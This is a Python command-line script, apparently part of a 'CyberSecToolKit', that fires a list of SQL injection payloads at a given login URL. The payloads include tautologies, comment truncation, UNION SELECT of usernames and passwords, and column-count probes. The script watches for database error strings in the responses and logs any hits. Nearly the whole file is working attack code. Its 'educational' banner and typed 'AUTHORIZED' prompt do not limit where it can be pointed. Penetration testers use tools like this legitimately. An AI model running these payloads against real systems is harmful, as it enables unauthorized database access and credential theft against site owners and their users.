#!/usr/bin/env python3
"""
SQL Injection Testing Module
ADMIN ONLY - Educational threat simulation for authorized testing environments
"""
import requests
import sys
import os
import json
from datetime import datetime

def sql_injection_test(target_url):
    """
    Simulates SQL injection attacks against a target URL.
    EDUCATIONAL PURPOSE ONLY - Use only on authorized test systems.
    """
    payloads = [
        "' OR '1'='1'; -- ",
        "' OR '1'='1'/*",
        "' UNION SELECT username, password FROM users -- ",
        "' AND 1=1 -- ",
        "admin'--",
        "' OR 1=1--",
        "1' OR '1' = '1",
        "' OR 'a'='a",
        "') OR ('1'='1",
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL, NULL--",
        "' UNION SELECT NULL, NULL, NULL--"
    ]

    print("[!] ========================================")
    print("[!] SQL INJECTION TEST MODULE")
    print("[!] EDUCATIONAL USE ONLY")
    print("[!] ========================================")
    print()
    print(f"[+] Starting SQL injection test on {target_url}...")
    print(f"[+] Testing {len(payloads)} different payloads...")
    print()

    results = []

    for idx, payload in enumerate(payloads, 1):
        data = {'username': payload, 'password': payload}
        try:
            print(f"[{idx}/{len(payloads)}] Testing payload: {payload[:50]}...")
            response = requests.post(target_url, data=data, timeout=10)

            # Check for common SQL error indicators
            error_indicators = [
                "sql", "mysql", "sqlite", "postgresql", "oracle",
                "syntax error", "database error", "query failed",
                "unexpected", "warning", "fatal"
            ]

            found_indicator = any(indicator in response.text.lower() for indicator in error_indicators)

            result = {
                "payload": payload,
                "status_code": response.status_code,
                "response_length": len(response.text),
                "potential_vulnerability": found_indicator,
                "timestamp": datetime.now().isoformat()
            }

            if found_indicator:
                print(f"    [!] POTENTIAL VULNERABILITY detected!")
                print(f"    Status: {response.status_code}, Length: {len(response.text)}")
            else:
                print(f"    [+] No vulnerability indicators found")

            results.append(result)

        except requests.exceptions.Timeout:
            print(f"    [-] Request timed out")
            results.append({"payload": payload, "error": "timeout"})
        except requests.exceptions.ConnectionError:
            print(f"    [-] Connection error")
            results.append({"payload": payload, "error": "connection_error"})
        except Exception as e:
            print(f"    [-] Error testing payload: {e}")
            results.append({"payload": payload, "error": str(e)})

    save_results(target_url, results)
    print()
    print("[+] SQL injection test completed")
    print(f"[+] Results saved to ./logs/sql_injection_results.log")

    return results

def save_results(target_url, results):
    """Save test results to log file"""
    log_dir = "./logs"
    os.makedirs(log_dir, exist_ok=True)

    log_file = f"{log_dir}/sql_injection_results.log"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    with open(log_file, "a") as f:
        f.write(f"\n{'='*70}\n")
        f.write(f"SQL INJECTION TEST RESULTS\n")
        f.write(f"Timestamp: {timestamp}\n")
        f.write(f"Target URL: {target_url}\n")
        f.write(f"{'='*70}\n\n")

        vulnerabilities_found = 0
        for result in results:
            if result.get('potential_vulnerability'):
                vulnerabilities_found += 1
                f.write(f"[!] POTENTIAL VULNERABILITY\n")
                f.write(f"    Payload: {result['payload']}\n")
                f.write(f"    Status Code: {result['status_code']}\n")
                f.write(f"    Response Length: {result['response_length']}\n\n")
            elif 'error' in result:
                f.write(f"[-] Error with payload: {result['payload']}\n")
                f.write(f"    Error: {result['error']}\n\n")

        f.write(f"\nSummary:\n")
        f.write(f"Total payloads tested: {len(results)}\n")
        f.write(f"Potential vulnerabilities found: {vulnerabilities_found}\n")
        f.write(f"\n{'='*70}\n\n")

    # Save JSON version
    json_file = f"{log_dir}/sql_injection_{int(datetime.now().timestamp())}.json"
    with open(json_file, "w") as jf:
        json.dump({
            "timestamp": timestamp,
            "target_url": target_url,
            "results": results
        }, jf, indent=2)

def main():
    print()
    print("[!] ========================================")
    print("[!] CyberSecToolKit - SQL Injection Tester")
    print("[!] EDUCATIONAL USE ONLY")
    print("[!] ========================================")
    print()
    print("[!] WARNING: Only use on authorized test systems!")
    print("[!] Unauthorized testing is illegal!")
    print()

    if len(sys.argv) > 1:
        target_url = sys.argv[1]
    else:
        target_url = input("Enter the target URL (e.g., http://testsite.local/login): ")

    if not target_url:
        print("[-] No target URL provided")
        sys.exit(1)

    # Confirm target is authorized
    print(f"\n[?] Confirm testing against: {target_url}")
    confirm = input("[?] Type 'AUTHORIZED' to continue: ")

    if confirm != "AUTHORIZED":
        print("[-] Test cancelled")
        sys.exit(1)

    sql_injection_test(target_url)

if __name__ == "__main__":
    main()
